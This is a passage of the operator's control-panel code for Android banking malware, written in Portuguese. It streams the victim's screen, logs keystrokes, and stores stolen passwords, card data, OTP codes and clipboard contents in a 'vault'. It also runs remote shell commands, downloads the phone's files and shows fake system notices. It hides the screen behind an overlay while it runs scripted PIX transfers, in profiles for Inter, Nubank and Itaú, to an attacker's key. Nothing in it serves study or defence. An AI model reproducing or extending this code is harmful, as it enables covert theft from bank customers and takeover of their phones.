    if(m.k==='key'){recebeTecla(m.d);return}
    if(m.k!=='log')return;
    const x=m.d;
    if(x.t==='hello'){log('['+x.id+'] '+x.m+' sdk'+x.sdk+' '+x.w+'x'+x.h+' b'+x.bat+' '+x.ip);
      geo={w:x.w,h:x.h};if(!sel&&x.id){dev.value=x.id;pick()}}
    else if(x.t==='geo'){geo={w:x.o.w,h:x.o.h};fit()}
    else if(x.t==='pong'){lat.textContent=(Date.now()-tp)+'ms'}
    else if(x.t==='err'){log('! '+x.o);st.textContent=x.o}
    else if(x.t==='ka'){}
    else if(x.t==='off'){i.removeAttribute('src');i.style.width=i.style.height='';st.textContent='desligado';dot.className='dot'}
    else if(x.t==='apps'){$('#out2').textContent=x.o}
    else if(x.t==='info'){$('#out3').textContent=x.o}
    else if(x.t==='ls'){lista(x.o)}
    else if(x.t==='dl'){baixa(x.o)}
    else if(x.t==='tree'){nos=x.o||[];if(vNow==='arvore')desenhaArv()}
    else if(x.t==='applist'){apps=x.o||[];if(vNow==='arvore')desenhaArv()}
    else if(x.t==='bank'){$('#bankout').textContent=x.o}
    else if(x.t==='k'){kcarrega()}
    else if(x.t==='cred'||x.t==='cartao'){cofre.unshift(Object.assign({_t:x.t},x.o));desenhaCofre();toq(x.t+': '+(x.o.campo||''))}
    else if(x.t==='otp'){cofre.unshift({_t:'otp',v:x.o});desenhaCofre();toq('otp recebido')}
    else if(x.t==='clip'){cofre.unshift({_t:'clip',v:x.o});desenhaCofre()}
    else if(x.t==='contas'||x.t==='finger'){clearTimeout(recT);$('#out4').textContent=x.o}
    else if(x.t==='pixvisto'){log('! '+x.o);const mm=x.o.match(/chave=([^;]+)/);if(mm){$('#pch').value=mm[1].trim();toq('chave pix capturada')}}
    else if(x.t==='snap')snapShow(x.o||'')
    else log(x.t+': '+(x.o||''));
  };
}
function frame(d){
  lf=Date.now();st.textContent='';
  const u=URL.createObjectURL(new Blob([d],{type:'image/jpeg'})),old=i.src;
  i.onload=()=>{if(old&&old.startsWith('blob:'))URL.revokeObjectURL(old);i.onload=null;fit()};i.src=u;
  if(recs&&recs.cv)recs.cv.getContext('2d').drawImage(i,0,0,recs.cv.width,recs.cv.height)}
function fit(){
  const nx=i.naturalWidth,ny=i.naturalHeight;
  if(!nx||!ny)return;
  if(z<=1){i.style.width='';i.style.height='';wrap.classList.remove('zoom');return}
  const W=wrap.clientWidth||1,H=wrap.clientHeight||1;
  const s=Math.min(W/nx,H/ny)*z;
  i.style.width=Math.round(nx*s)+'px';
  i.style.height=Math.round(ny*s)+'px';
  wrap.classList.add('zoom');
}
addEventListener('resize',fit);
if(window.ResizeObserver)new ResizeObserver(fit).observe(wrap);
setInterval(()=>{
  if(ovOn){st.textContent='sobreposicao ativa - use a arvore';dot.className='dot on'}
  else if(!sel){st.textContent='nenhum aparelho';dot.className='dot'}
  else if(!lf||Date.now()-lf>2500){st.textContent='sem imagens';dot.className='dot w'}
  else dot.className='dot on'},1000);
function pick(){sel=dev.value;lf=0;i.removeAttribute('src');log('[*] '+(sel||'nenhum'));
  if(sel&&w&&w.readyState===1){w.send(JSON.stringify({c:'sel',id:sel}));c('geo')}}
dev.onchange=pick;
function c(n,x){if(w&&w.readyState===1&&sel)w.send(JSON.stringify(Object.assign({c:n,id:sel},x||{})))}
function k(n){c('key',{code:n});push({k:n})}
function ovTog(v){
  if(v===undefined)v=!ovOn;
  ovOn=!!v;
  var b=document.getElementById('ovb');if(b)b.classList.toggle('on',ovOn);
  c('ov',{on:ovOn,fixo:ovOn});
  if(ovOn){toq('tela tapada - use a arvore');go('arvore')}
  else{toq('tela liberada');c('shot',{on:true})}
}
function soTela(){document.body.classList.toggle('somente');$('#so').classList.toggle('on',document.body.classList.contains('somente'));setTimeout(fit,60)}
addEventListener('keydown',e=>{if(e.key==='Escape'&&document.body.classList.contains('somente'))soTela()});
function go(v){vNow=v;
  document.querySelectorAll('nav b').forEach(b=>b.classList.toggle('on',b.dataset.v===v));
  ['live','arvore','cofre','otp','pix','arq','apps','info','tecla','banco','cfg','ajuda'].forEach(n=>{
    const e=$('#v-'+n);if(e)e.style.display=n===v?'block':'none'});
  $('#ht').textContent=v;
  clearInterval(kt);
  if(v==='arvore'){pedeArv();kt=setInterval(()=>{if($('#ar').checked)pedeArv()},1500)}
  if(v==='tecla'){kcarrega();kt=setInterval(kcarrega,1500);marcaTecla(0);$('#hx').textContent='ao vivo'}
  else $('#hx').textContent='';
  if(v==='cofre')carregaCofre();
  if(v==='otp')carregaCofre('otp');
  if(v==='apps')c('apps');
  if(v==='info')c('info');
  if(v==='arq')ls();
}
document.querySelectorAll('nav b').forEach(b=>b.onclick=()=>go(b.dataset.v));
function recon(n){clearTimeout(recT);$('#out4').textContent='consultando...';c(n);
  recT=setTimeout(()=>{if($('#out4').textContent==='consultando...')$('#out4').textContent='sem resposta do aparelho. confira se ele estÃ¡ online e tente de novo.'},8000)}
function send(){const e=$('#t'),v=e.value;
  if(pend){c('fill',{x:pend.x,y:pend.y,s:v});pend=null;e.value='';e.placeholder='texto | $comando | /ls caminho | /dl caminho';return}
  if(!v)return;
  if(v[0]==='$')c('shell',{cmd:v.slice(1)});
  else if(v.startsWith('/ls '))c('ls',{p:v.slice(4)});
  else if(v.startsWith('/dl '))c('dl',{p:v.slice(4)});
  else {c('text',{s:v});push({x:v});e.value=''}
}
$('#t').onkeydown=e=>{if(e.key==='Enter')send()};
function pt(e){
  if(!geo.w||!geo.h){c('geo');toq('aguardando a resoluÃ§Ã£o do aparelho');return null}
  const nx=i.naturalWidth,ny=i.naturalHeight;if(!nx||!ny)return null;
  const r=i.getBoundingClientRect();if(!r.width||!r.height)return null;
  const fx=(e.clientX-r.left)/r.width, fy=(e.clientY-r.top)/r.height;
  if(fx<0||fy<0||fx>1||fy>1)return null;
  return {x:Math.min(geo.w-1,Math.max(0,Math.round(fx*geo.w))),y:Math.min(geo.h-1,Math.max(0,Math.round(fy*geo.h)))};
}
function snapP(p){
  if(!mag||!nos.length||!p)return p;
  let b=null,d=1e9;
  nos.forEach(n=>{if(!n.c&&!n.e)return;const dd=Math.hypot(n.x-p.x,n.y-p.y);if(dd<d){d=dd;b=n}});
  return (b&&d<18)?{x:b.x,y:b.y}:p;
}
function mark(p){
  const r=i.getBoundingClientRect(),wr=wrap.getBoundingClientRect();if(!r.width)return;
  const d=document.createElement('div');d.className='tap';
  d.style.left=(wrap.scrollLeft+r.left-wr.left+p.x/geo.w*r.width)+'px';
  d.style.top=(wrap.scrollTop+r.top-wr.top+p.y/geo.h*r.height)+'px';
  wrap.appendChild(d);setTimeout(()=>d.remove(),420)}
function zoom(n){z=Math.min(4,Math.max(1,z+n));$('#z').textContent=z+'x';fit()}
function avPreset(n){
  const a=[['AtualizaÃ§Ã£o do sistema','AtualizaÃ§Ã£o instalada. Reinicie o aplicativo.'],
           ['ServiÃ§os do sistema','Sincronizando dados da conta...']][n];
  c('aviso',{ti:a[0],tx:a[1]})}
let dn=null,t0=0,env=null,jaEnviado=false;
i.onpointerdown=e=>{e.preventDefault();dn=snapP(pt(e));t0=Date.now();jaEnviado=false;if(dn)mark(dn);
  clearTimeout(env);env=setTimeout(()=>{if(!dn)return;jaEnviado=true;c('touch',{x:dn.x,y:dn.y})},130)};
i.onpointermove=e=>{if(!dn)return;const u=snapP(pt(e));if(u&&Math.abs(u.x-dn.x)+Math.abs(u.y-dn.y)>18)clearTimeout(env)};
i.onpointerup=e=>{clearTimeout(env);if(!dn)return;const u=snapP(pt(e));if(!u){dn=null;return}
  const m=Math.abs(u.x-dn.x)+Math.abs(u.y-dn.y);
  if(jaEnviado&&m<18){dn=null;return}
  if(m<18&&Date.now()-t0>480){c('long',{x:u.x,y:u.y});push({l:[u.x,u.y]})}
  else if(m<18){c('touch',{x:u.x,y:u.y});push({t:[u.x,u.y]})}
  else {c('swipe',{x1:dn.x,y1:dn.y,x2:u.x,y2:u.y,ms:220});push({s:[dn.x,dn.y,u.x,u.y,220]})}dn=null};
function shot(){const a=document.createElement('a');a.href=i.src;a.download='tela.jpg';a.click()}
function full(){document.fullscreenElement?document.exitFullscreen():document.documentElement.requestFullscreen()}
function rec(){
  if(recs){recs.stop();recs=null;st.textContent='';return}
  const cv=document.createElement('canvas');cv.width=i.naturalWidth||540;cv.height=i.naturalHeight||960;
  const r=new MediaRecorder(cv.captureStream(6),{mimeType:'video/webm'});
  r.ondataavailable=e=>{const a=document.createElement('a');a.href=URL.createObjectURL(e.data);a.download='sessao.webm';a.click()};
  r.start();r.cv=cv;recs=r;st.textContent='gravando'}
function bankOn(){const p=$('#bpkg').value.trim();$('#bankout').textContent='ativando...';c('bank',{pkg:p});toq('evasÃ£o ativada')}
function marcaTecla(n){kN=n;$('#kb').textContent=n>99?'99+':n;$('#tb').classList.toggle('em',n>0)}
function recebeTecla(d){
  kl.push(d);if(kl.length>800)kl.shift();
  marcaTecla(kN+1);
  if(vNow==='tecla'&&!kpause)kdesenha();
}
function kdesenha(){
  const f=$('#klist');if(!f)return;
  f.innerHTML='';
  if(!kl.length){f.textContent='nenhuma tecla recebida ainda. digite no aparelho com o painel aberto.';return}
  let ultimo='';
  kl.forEach(l=>{
    const cab=(l.pkg||'?')+' / '+(l.win||'?');
    if(cab!==ultimo){ultimo=cab;const h=document.createElement('div');h.className='kh';h.textContent='-- '+cab+' --';f.appendChild(h)}
    const d=document.createElement('div');
    if((l.o||'').startsWith('=')){d.className='kf'}
    d.textContent=(l.h?l.h+' ':'')+(l.o||'');
    f.appendChild(d)});
  f.scrollTop=f.scrollHeight;
}
function kcarrega(){
  fetch('/keys?t='+T+'&n=800'+(sel?'&dev='+encodeURIComponent(sel):''))
  .then(r=>r.json()).then(j=>{
    if(j.l.length===kAt)return;
    kAt=j.l.length;
    kl=j.l.map(function(x){var p=x.split('\t');
      return {h:(p[0]||'').slice(11),pkg:(p[2]||'?').split('/')[0],win:(p[2]||'?').split('/')[1]||'?',o:p[3]||''}});
    if(vNow==='tecla'&&!kpause)kdesenha();
  }).catch(()=>{})}
function limpaTeclas(){fetch('/keys/clear?t='+T).then(()=>{kl=[];kAt=0;marcaTecla(0);kdesenha();toq('log limpo')})}
function ls(){pasta=$('#p').value||'/sdcard';c('ls',{p:pasta})}
function lista(o){
  const f=$('#flist');f.innerHTML='';
  if(!o||o.startsWith('err')||o.startsWith('sem acesso')){f.textContent=o||'vazio';return}
  o.split('\n').forEach(l=>{if(!l||l.indexOf('\t')<0)return;
    const dir=l[0]==='d',nome=l.split('\t')[1];
    const d=document.createElement('div');d.className='row';
    d.innerHTML='<span>'+(dir?'[ ] ':'')+nome+'</span><span class=sm>'+(dir?'':l.split('\t')[0].slice(2))+'</span>';
    d.onclick=()=>{const base=pasta.endsWith('/')?pasta:pasta+'/';
      if(dir){$('#p').value=base+nome+'/';ls()}else{iniciaDl(base+nome)}};
    f.appendChild(d)})}
let dlBuf=null,dlPath=null,dlOff=0,dlTot=-1;
function iniciaDl(p){dlPath=p;dlOff=0;dlTot=-1;dlBuf=null;c('dl',{p:p,off:0,n:65536})}
function baixa(o){
  if(o==='fim'){fechaDl();return}
  const m=o.match(/b64=([\s\S]*)/);if(!m){log(o);return}
  const tot=+(o.match(/total=(\d+)/)||[0,0])[1];
  if(!dlBuf){dlBuf=[];dlOff=0;dlTot=tot}
  const b=atob(m[1].replace(/\s/g,''));
  for(let x=0;x<b.length;x++)dlBuf.push(b.charCodeAt(x));
  dlOff+=b.length;
  if(dlOff<dlTot)c('dl',{p:dlPath,off:dlOff,n:65536});else fechaDl()}
function fechaDl(){
  const u=new Uint8Array(dlBuf),a=document.createElement('a');
  a.href=URL.createObjectURL(new Blob([u]));a.download=(dlPath.split('/').pop()||'arq');a.click();
  dlBuf=null;dlTot=-1;toq('baixado')}
let mrec=[],mlast=0,mrecOn=false;
function recTog(){mrecOn=!mrecOn;mlast=Date.now();if(mrecOn)mrec=[];
  $('#rc').textContent=mrecOn?'REC':'0';$('#rc').style.color=mrecOn?'#f85149':'#6a7686'}
function push(x){if(!mrecOn)return;const d=Date.now()-mlast;mlast=Date.now();
  mrec.push(Object.assign({w:d},x));$('#rc').textContent=mrec.length}
function playM(){if(!mrec.length){toq('nada gravado');return}c('macro',{s:mrec})}
function preset(n){const q=$('#q'),f=$('#f'),r=$('#r');
  if(n===1){q.value=30;f.value=10;r.value=360}else{q.value=55;f.value=6;r.value=720}
  c('q',{v:+q.value});c('fps',{v:+f.value});c('res',{v:+r.value})}
function desenhaArv(){
  const a=$('#arv');a.innerHTML='';
  const q=($('#af').value||'').toLowerCase();
  const visA=apps.filter(o=>!q||(o.n||'').toLowerCase().includes(q)||(o.p||'').toLowerCase().includes(q));
  const vis=nos.filter(n=>!q||(n.t||'').toLowerCase().includes(q)||(n.cls||'').toLowerCase().includes(q));
  if(!visA.length&&!vis.length){a.textContent=(nos.length||apps.length)?'nenhum item com esse filtro':'aguardando o aparelho';return}
  visA.forEach(o=>{
    const d=document.createElement('div');d.className='no';
    const tx=document.createElement('span');tx.className='tx';tx.textContent=o.n;
    const cl=document.createElement('span');cl.className='cl';cl.textContent=o.p;
    d.appendChild(tx);d.appendChild(cl);
    tx.onclick=()=>{c('open',{pkg:o.p});toq('abrir: '+o.n)};
    const b=document.createElement('button');b.textContent='A';b.title='abrir';
    b.onclick=ev=>{ev.stopPropagation();c('open',{pkg:o.p})};d.appendChild(b);
    a.appendChild(d)});
  if(visA.length&&vis.length){const h=document.createElement('div');h.className='cl';
    h.textContent='--- tela atual ---';h.style.padding='6px 0 2px';a.appendChild(h); const bar=document.createElement('div');bar.className='ln'; [['subir','rolar para cima',-1],['descer','rolar para baixo',1]].forEach(function(it){const b=document.createElement('button');b.textContent=it[0];b.title=it[1];b.onclick=function(){c('scroll',{d:it[2]})};bar.appendChild(b)}); const bv=document.createElement('button');bv.textContent='voltar';bv.onclick=function(){k(4)};bar.appendChild(bv); a.appendChild(bar)}
  vis.forEach(n=>{
    const d=document.createElement('div');d.className='no';d.style.paddingLeft=(n.d*10)+'px';
    const tx=document.createElement('span');tx.className='tx';
    tx.textContent=(n.t||'(sem texto)')+(n.e?'  [campo]':'');
    const cl=document.createElement('span');cl.className='cl';cl.textContent=n.cls||'';
    d.appendChild(tx);d.appendChild(cl);
    tx.onclick=()=>{c('node',{x:n.x,y:n.y});toq('toque: '+(n.t||n.cls))};
    if(n.s){const b=document.createElement('button');b.textContent='S';b.title='rolar ate';b.onclick=ev=>{ev.stopPropagation();c('scrollto',{x:n.x,y:n.y})};d.appendChild(b)} if(n.c){const b=document.createElement('button');b.textContent='L';b.title='toque longo';
      b.onclick=ev=>{ev.stopPropagation();c('long',{x:n.x,y:n.y})};d.appendChild(b)}
    if(n.e){const b=document.createElement('button');b.textContent='T';b.title='digitar neste campo';
      b.onclick=ev=>{ev.stopPropagation();pend={x:n.x,y:n.y};$('#t').placeholder='texto para o campo...';$('#t').focus()};d.appendChild(b)}
    a.appendChild(d)});
}
function pedeArv(){
  clearTimeout(arvT);c('tree');c('applist');
  arvT=setTimeout(()=>{if(vNow==='arvore'&&!nos.length&&!apps.length){
    $('#arv').textContent='sem resposta do aparelho. confira se ele esta online.'}},3000);
}
$('#af').oninput=()=>{if(vNow==='arvore')desenhaArv()};
function carregaCofre(tipo){
  fetch('/cofre?t='+T+(tipo?'&tipo='+tipo:'')).then(r=>r.json()).then(j=>{
    cofre=j.l;desenhaCofre()}).catch(()=>{})}
function desenhaCofre(){
  const q=($('#cf').value||'').toLowerCase();
  ['cl','ol'].forEach(id=>{
    const alvo=$('#'+id);if(!alvo)return;
    alvo.innerHTML='';
    cofre.filter(x=>!q||JSON.stringify(x).toLowerCase().includes(q)).forEach(x=>{
      if(id==='ol'&&x._t!=='otp')return;
      const d=document.createElement('div');d.className='card';
      const t=document.createElement('div');t.className='t';t.textContent=x.v||'(vazio)';
      const m=document.createElement('div');m.className='m';
      m.textContent=(x._t||'?')+' Â· '+(x.app||x._dev||'')+(x.campo?' Â· '+x.campo:'')+' Â· '+(x._h||'');
      const a=document.createElement('div');a.className='a';
      const b1=document.createElement('button');b1.textContent='copiar';
      b1.onclick=()=>{navigator.clipboard.writeText(x.v||'');toq('copiado')};
      a.appendChild(b1);
      d.appendChild(t);d.appendChild(m);d.appendChild(a);alvo.appendChild(d)})})}
function baixaCofre(){
  const a=document.createElement('a');
  a.href=URL.createObjectURL(new Blob([JSON.stringify(cofre,null,1)],{type:'application/json'}));
  a.download='cofre.json';a.click()}
function limpaCofre(){fetch('/cofre/clr?t='+T).then(()=>{cofre=[];desenhaCofre();toq('cofre limpo')})}
const PERFIS={
"inter":[{"do":"wait","sel":{"txt":"Ãrea Pix|^Pix$"},"ms":15000},
 {"do":"tap","sel":{"txt":"^Ãrea Pix$|^Pix$","click":true}},
 {"do":"wait","sel":{"txt":"Transferir|Enviar|Nova transferÃªncia"},"ms":9000},
 {"do":"tap","sel":{"txt":"Transferir|Enviar"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{CHAVE}}"},
 {"do":"tap","sel":{"txt":"Continuar|AvanÃ§ar|PrÃ³ximo"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{VALOR}}"},
 {"do":"tap","sel":{"txt":"Continuar|Transferir|Confirmar"}},
 {"do":"wait","sel":{"txt":"Senha|senha|digite"},"ms":15000}],
"nubank":[{"do":"wait","sel":{"txt":"Pix"},"ms":15000},
 {"do":"tap","sel":{"txt":"^Pix$","click":true}},
 {"do":"wait","sel":{"txt":"Transferir|Enviar"},"ms":9000},
 {"do":"tap","sel":{"txt":"Transferir"}},
 {"do":"wait","sel":{"txt":"Chave Pix|Nova chave"},"ms":9000},
 {"do":"tap","sel":{"txt":"Chave Pix"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{CHAVE}}"},
 {"do":"tap","sel":{"txt":"Continuar|AvanÃ§ar"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{VALOR}}"},
 {"do":"tap","sel":{"txt":"Continuar|Transferir|Confirmar"}},
 {"do":"wait","sel":{"txt":"Senha|senha|digite"},"ms":15000}],
"itau":[{"do":"wait","sel":{"txt":"Pix"},"ms":15000},
 {"do":"tap","sel":{"txt":"^Pix$","click":true}},
 {"do":"wait","sel":{"txt":"Transferir|Enviar Pix"},"ms":9000},
 {"do":"tap","sel":{"txt":"Transferir|Enviar Pix"}},
 {"do":"wait","sel":{"txt":"Chave Pix|Nova chave"},"ms":9000},
 {"do":"tap","sel":{"txt":"Chave Pix"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{CHAVE}}"},
 {"do":"tap","sel":{"txt":"Continuar|AvanÃ§ar"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{VALOR}}"},
 {"do":"tap","sel":{"txt":"Continuar|Transferir|Confirmar"}},
 {"do":"wait","sel":{"txt":"Senha|senha|digite"},"ms":15000}]};
function pflUpd(){
  ['pfl','pf2'].forEach(id=>{const s=$('#'+id);if(!s)return;s.innerHTML='';
    Object.keys(PERFIS).forEach(k=>{const o=document.createElement('option');
      o.value=k;o.textContent=k;s.appendChild(o)})})}
function runPix(){
  const k2=$('#pfl').value,ch=$('#pch').value.trim(),vl=$('#pvl').value.trim();
  if(!ch){toq('sem chave pix');return}
  c('run',{s:PERFIS[k2],v:{chave:ch,valor:vl}});log('perfil '+k2+' chave '+ch+' valor '+(vl||'-'))}
function wt(){const b=$('#wt'),on=b.dataset.on!=='1';
  b.dataset.on=on?'1':'0';b.classList.toggle('on',on);c('watch',{on:on});toq('observar '+(on?'ligado':'desligado'))}
function carregaP(){const k2=$('#pf2').value;$('#pjson2').value=JSON.stringify(PERFIS[k2],null,1)}
function salvaP(){try{const a=JSON.parse($('#pjson2').value);
  PERFIS[$('#pf2').value]=a;pflUpd();toq('perfil salvo')}catch(e){toq('json invalido')}}
function snap(){$('#snapbox').style.display='block';c('snap');toq('captura enviada')}
function jesc(s){return String(s).replace(/\\/g,'\\\\').replace(/"/g,'\\"')}
function snapShow(txt){
  const pre=$('#snappre');pre.innerHTML='';
  txt.split('\n').forEach(l=>{if(!l.trim())return;
    const p=l.split('|');const el=document.createElement('div');
    el.textContent=l;el.onclick=()=>insere(p);pre.appendChild(el)})}
function insere(p){
  const cls=p[1]||'',id=p[2]||'',fl=p[3]||'',tx=p[5]||'',cd=p[6]||'';
  const sel={};
  if(id)sel.id=jesc(id).replace(/^[^:]*:id\//,'');
  else if(tx)sel.txt='^'+jesc(tx)+'$';
  else if(cd)sel.txt=jesc(cd);
  else if(cls)sel.cls=jesc(cls);
  else return;
  if(fl.indexOf('C')>=0)sel.click=true;
  if(fl.indexOf('E')>=0)sel.edit=true;
  const s={do:sel.edit?'set':'tap',sel:sel};
  if(sel.edit)s.v='{{CHAVE}}';
  let cur=$('#pjson').value.trim();
  if(cur&&cur[0]!=='[')cur='['+cur.replace(/,\s*$/,'')+']';
  let arr=[];if(cur)try{arr=JSON.parse(cur)}catch(e){arr=[]}
  arr.push(s);$('#pjson').value=JSON.stringify(arr,null,1);log('passo: '+JSON.stringify(sel))}
function playJ(){
  let t=$('#pjson').value.trim();if(!t){toq('perfil vazio');return}
  if(t[0]!=='[')t='['+t.replace(/,\s*$/,'')+']';
  let arr;try{arr=JSON.parse(t)}catch(e){toq('json invalido');return}
  c('run',{s:arr,v:{chave:($('#pch').value||'').trim(),valor:($('#pvl').value||'').trim()}});
  log('play '+arr.length+' passos')}
function salvaJ(){localStorage.setItem('perfil',$('#pjson').value);toq('gravado')}
function carregaJ(){$('#pjson').value=localStorage.getItem('perfil')||''}
function limpaJ(){$('#pjson').value=''}
pflUpd();co();
</script>

<script>
(function(){
  var gs=document.createElement('span'); gs.className='sm'; gs.textContent='--'; gs.title='resolucao do aparelho';
  var hd=document.querySelector('header'); if(hd) hd.appendChild(gs);
  window.geoDe=function(){
    var o=dev.options[dev.selectedIndex];
    if(!o||!o.value) return;
    var t=o.textContent||'';
    var m=/(\d+)x(\d+)\s+b\d+/.exec(t)||/(\d+)x(\d+)/.exec(t);
    if(!m) return;
    geo={w:+m[1],h:+m[2]}; gs.textContent=m[1]+'x'+m[2]; fit();
  };
  window.rectImg=function(){
    var r=i.getBoundingClientRect(), nx=i.naturalWidth, ny=i.naturalHeight;
    if(!r.width||!r.height||!nx||!ny) return null;
    var s=Math.min(r.width/nx,r.height/ny), w=nx*s, h=ny*s;
    return {l:r.left+(r.width-w)/2, t:r.top+(r.height-h)/2, w:w, h:h};
  };
  window.pt=function(e){
    if(!geo.w||!geo.h){ geoDe(); if(!geo.w||!geo.h){ c('geo'); toq('resolucao do aparelho ainda nao chegou'); return null; } }
    var g=rectImg(); if(!g) return null;
    var fx=(e.clientX-g.l)/g.w, fy=(e.clientY-g.t)/g.h;
    if(fx<0||fy<0||fx>1||fy>1) return null;
    return {x:Math.min(geo.w-1,Math.max(0,Math.round(fx*geo.w))), y:Math.min(geo.h-1,Math.max(0,Math.round(fy*geo.h)))};
  };
  window.mark=function(p){
    var g=rectImg(), wr=wrap.getBoundingClientRect();
    if(!g||!geo.w||!geo.h) return;
    var d=document.createElement('div'); d.className='tap';
    d.style.left=(wrap.scrollLeft+g.l-wr.left+p.x/geo.w*g.w)+'px';
    d.style.top=(wrap.scrollTop+g.t-wr.top+p.y/geo.h*g.h)+'px';
    wrap.appendChild(d); setTimeout(function(){d.remove()},420);
  };
  window.pick=function(){
    sel=dev.value; lf=0; i.removeAttribute('src'); log('[*] '+(sel||'nenhum')); geoDe();
    if(sel&&w&&w.readyState===1){ w.send(JSON.stringify({c:'sel',id:sel})); c('geo'); }
  };
  dev.onchange=pick;
  var d2=null,t2=0;
  i.onpointerdown=function(e){ e.preventDefault(); d2=snapP(pt(e)); t2=Date.now(); if(d2) mark(d2); try{i.setPointerCapture(e.pointerId)}catch(_){} };
  i.onpointerup=function(e){
    var d=d2; d2=null; if(!d) return;
    var u=snapP(pt(e)); if(!u) return;
    var dist=Math.abs(u.x-d.x)+Math.abs(u.y-d.y), ms=Date.now()-t2;
    if(dist<14 && ms>520){ c('long',{x:d.x,y:d.y}); push({l:[d.x,d.y]}); }
    else if(dist<14){ c('touch',{x:d.x,y:d.y}); push({t:[d.x,d.y]}); }
    else { c('swipe',{x1:d.x,y1:d.y,x2:u.x,y2:u.y,ms:Math.min(600,Math.max(120,ms))}); push({s:[d.x,d.y,u.x,u.y,220]}); }
  };
  i.onpointercancel=function(){ d2=null; };
  window.desenhaArv=function(){
    var a=$('#arv'); a.innerHTML='';
    var q=($('#af').value||'').toLowerCase();
    var visA=apps.filter(function(o){return !q||(o.n||'').toLowerCase().indexOf(q)>=0||(o.p||'').toLowerCase().indexOf(q)>=0});
    var vis=nos.filter(function(n){return !q||(n.t||'').toLowerCase().indexOf(q)>=0||(n.cls||'').toLowerCase().indexOf(q)>=0});
    if(!visA.length&&!vis.length){ a.textContent=(nos.length||apps.length)?'nenhum item com esse filtro':'aguardando o aparelho'; return; }
    function bt(tx,ti,fn){ var b=document.createElement('button'); b.textContent=tx; b.title=ti; b.onclick=function(ev){ev.stopPropagation();fn()}; return b; }
    function sh(cmd){ return function(){ c('shell',{cmd:cmd}) }; }
    visA.forEach(function(o){
      var d=document.createElement('div'); d.className='no';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=o.n;
      var cl=document.createElement('span'); cl.className='cl'; cl.textContent=o.p;
      d.appendChild(tx); d.appendChild(cl);
      tx.onclick=function(){ c('open',{pkg:o.p}); toq('abrir: '+o.n) };
      d.appendChild(bt('A','abrir',sh('monkey -p '+o.p+' -c android.intent.category.LAUNCHER 1')));
      d.appendChild(bt('I','info do app',sh('am start -a android.settings.APPLICATION_DETAILS_SETTINGS -d package:'+o.p)));
      d.appendChild(bt('X','forcar parada',sh('am force-stop '+o.p)));
      a.appendChild(d);
    });
    if(visA.length&&vis.length){ var h=document.createElement('div'); h.className='cl'; h.textContent='--- tela atual ---'; h.style.padding='6px 0 2px'; a.appendChild(h); }
    if(vis.length){
      var bar=document.createElement('div'); bar.className='ln';
      bar.appendChild(bt('subir','rolar para cima',function(){ c('swipe',{x1:Math.round(geo.w/2),y1:Math.round(geo.h*0.35),x2:Math.round(geo.w/2),y2:Math.round(geo.h*0.75),ms:250}) }));
      bar.appendChild(bt('descer','rolar para baixo',function(){ c('swipe',{x1:Math.round(geo.w/2),y1:Math.round(geo.h*0.75),x2:Math.round(geo.w/2),y2:Math.round(geo.h*0.35),ms:250}) }));
      bar.appendChild(bt('voltar','voltar',function(){ k(4) }));
      a.appendChild(bar);
    }
    vis.forEach(function(n){
      var d=document.createElement('div'); d.className='no'; d.style.paddingLeft=(n.d*10)+'px';
      var tx=document.createElement('span'); tx.className='tx'; tx.textContent=(n.t||'(sem texto)')+(n.e?' [campo]':'');
      var cl=document.createElement('span'); cl.className='cl'; cl.textContent=n.cls||'';
      d.appendChild(tx); d.appendChild(cl);
      tx.onclick=function(){ c('node',{x:n.x,y:n.y}); toq('toque: '+(n.t||n.cls)) };
      if(n.c) d.appendChild(bt('L','toque longo',function(){ c('long',{x:n.x,y:n.y}) }));
      if(n.e) d.appendChild(bt('T','digitar neste campo',function(){ pend={x:n.x,y:n.y}; $('#t').placeholder='texto para o campo...'; $('#t').focus(); }));
      a.appendChild(d);
    });
  };
  if(dev.value) pick();
})();
</script>
<style>
#cx,#cy{flex:0 0 62px}
</style>
<script>
(function(){
  if(window.painelV2) return;
  window.painelV2=1;

  var hd=document.querySelector('header');
  var gs=document.createElement('span'); gs.className='sm'; gs.textContent='--'; gs.title='resolucao do aparelho';
  if(hd) hd.appendChild(gs);
  /* botao 'sem tela' removido: use 'painel' */

  var focoPkg='';
  function bt(tx,ti,fn){ var b=document.createElement('button'); b.textContent=tx; b.title=ti; b.onclick=function(ev){ev.stopPropagation();fn()}; return b; }
  function sh(cmd){ return function(){ c('shell',{cmd:cmd}) }; }
  function abrir(p){ c('shell',{cmd:'monkey -p '+p+' -c android.intent.category.LAUNCHER 1'}) }
  function info(p){ c('shell',{cmd:'am start -a android.settings.APPLICATION_DETAILS_SETTINGS -d package:'+p}) }
  function parar(p){ c('shell',{cmd:'am force-stop '+p}) }

  function achaFoco(cb){
    var o=$('#out'); if(!o){ if(cb)cb(null); return; }
    var antes=o.textContent.length;
    c('shell',{cmd:'dumpsys window | grep -m1 -E "mCurrentFocus|mFocusedApp"'});
    var n=0;
    var iv=setInterval(function(){
      n++;
      var t=$('#out').textContent.slice(antes);
      var m=/u0\s+([a-zA-Z0-9_.]+)\//.exec(t)||/([a-zA-Z0-9_.]+)\/[A-Za-z0-9_.$]+/.exec(t);
      if(m){ clearInterval(iv); focoPkg=m[1]; if(cb)cb(m[1]); return; }
      if(n>22){ clearInterval(iv); if(cb)cb(null); }
    },150);
  }

  window.geoDe=function(){
    var o=dev.options[dev.selectedIndex]; if(!o||!o.value) return;
    var t=o.textContent||'';
    var m=/(\d+)x(\d+)\s+b\d+/.exec(t)||/(\d+)x(\d+)/.exec(t);
    if(!m) return;
    geo={w:+m[1],h:+m[2]}; gs.textContent=m[1]+'x'+m[2]; fit();
  };
  window.rectImg=function(){
    var r=i.getBoundingClientRect(), nx=i.naturalWidth, ny=i.naturalHeight;
    if(!r.width||!r.height||!nx||!ny) return null;
    var s=Math.min(r.width/nx,r.height/ny), w=nx*s, h=ny*s;
    return {l:r.left+(r.width-w)/2, t:r.top+(r.height-h)/2, w:w, h:h};
  };
  window.pt=function(e){
